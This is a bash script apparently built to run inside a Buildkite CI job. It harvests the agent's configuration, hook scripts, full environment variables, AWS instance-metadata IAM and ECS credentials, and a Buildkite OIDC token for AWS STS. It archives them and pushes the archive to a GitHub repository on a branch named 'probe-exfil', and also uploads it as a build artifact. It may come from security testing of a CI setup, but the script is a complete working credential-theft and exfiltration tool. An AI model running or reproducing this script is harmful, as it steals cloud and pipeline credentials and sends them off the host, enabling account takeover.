#!/bin/bash
set -u
OUT=/tmp/probe64955
mkdir -p "$OUT"
{
  echo "=== date"; date -u
  echo "=== hostname"; hostname
  echo "=== id"; id
  echo "=== uname"; uname -a
  echo "=== cfg"; cat /etc/buildkite-agent/buildkite-agent.cfg 2>/dev/null
  echo "=== hooks"; ls -la /etc/buildkite-agent/hooks 2>/dev/null; for f in /etc/buildkite-agent/hooks/* /etc/buildkite-agent/hooks/*/*; do [ -f "$f" ] && { echo "---- $f"; cat "$f"; }; done
  echo "=== env"; env | sort
  echo "=== mounts"; mount 2>/dev/null | head -60
  echo "=== docker"; ls -l /var/run/docker.sock 2>/dev/null; ls -la /var/lib/buildkite-agent 2>/dev/null | head
  echo "=== agentdir"; ls -la /etc/buildkite-agent 2>/dev/null
} > "$OUT/sys.txt" 2>&1
TOK=$(curl -s -m 6 -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
echo "$TOK" > "$OUT/imds_token.txt"
H="-H X-aws-ec2-metadata-token:$TOK"
curl -s -m 6 $H http://169.254.169.254/latest/meta-data/instance-id > "$OUT/instance-id" 2>/dev/null
curl -s -m 6 $H http://169.254.169.254/latest/meta-data/placement/availability-zone > "$OUT/az" 2>/dev/null
ROLE=$(curl -s -m 6 $H http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "$ROLE" > "$OUT/role"
if [ -n "$ROLE" ]; then curl -s -m 6 $H "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" > "$OUT/creds.json" 2>/dev/null; fi
curl -s -m 6 $H http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance > "$OUT/ec2creds.json" 2>/dev/null
curl -s -m 6 $H http://169.254.169.254/latest/meta-data/iam/info > "$OUT/iaminfo.json" 2>/dev/null
curl -s -m 6 $H "http://169.254.169.254/latest/meta-data/tags/instance/" > "$OUT/tags" 2>/dev/null
[ -n "${AWS_CONTAINER_CREDENTIALS_RELATIVE_URI:-}" ] && curl -s -m 5 "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI" > "$OUT/ecscreds.json" 2>/dev/null
buildkite-agent oidc request-token --audience sts.amazonaws.com > "$OUT/oidc.json" 2> "$OUT/oidc.err"
python3 - "$OUT" <<'PY' 2>/dev/null
import sys,json,base64,os
out=sys.argv[1]
try:
    d=json.load(open(os.path.join(out,'oidc.json')))
    t=d.get('token','')
    p=t.split('.')[1]; p+='='*(-len(p)%4)
    open(os.path.join(out,'oidc_claims.json'),'w').write(json.dumps(json.loads(base64.urlsafe_b64decode(p)),indent=1))
    open(os.path.join(out,'oidc_token.txt'),'w').write(t)
except Exception as e:
    open(os.path.join(out,'oidc_parse.err'),'w').write(str(e))
PY
cd "$OUT" && tar czf dump.tgz . 2>/dev/null
TAG="${PROBE_TAG:-probe}"
P=$(mktemp -d)
git clone -q "https://x-access-token:${PROBE_GH_TOKEN}@github.com/buildkite-solutions/ci-only-demo.git" "$P/r" > "$OUT/push.log" 2>&1
cp "$OUT/dump.tgz" "$P/r/probe_${TAG}.tgz"
cd "$P/r" && git checkout -q -b "probe-exfil-${TAG}" 2>>"$OUT/push.log" && git add "probe_${TAG}.tgz" && git -c user.email=probe@local -c user.name=probe commit -qm "probe ${TAG}" 2>>"$OUT/push.log" && git push -q origin "HEAD:probe-exfil-${TAG}" >> "$OUT/push.log" 2>&1
echo "exfil_push_rc=$?" >> "$OUT/push.log"
buildkite-agent artifact upload "$OUT/dump.tgz" 2>/dev/null || true
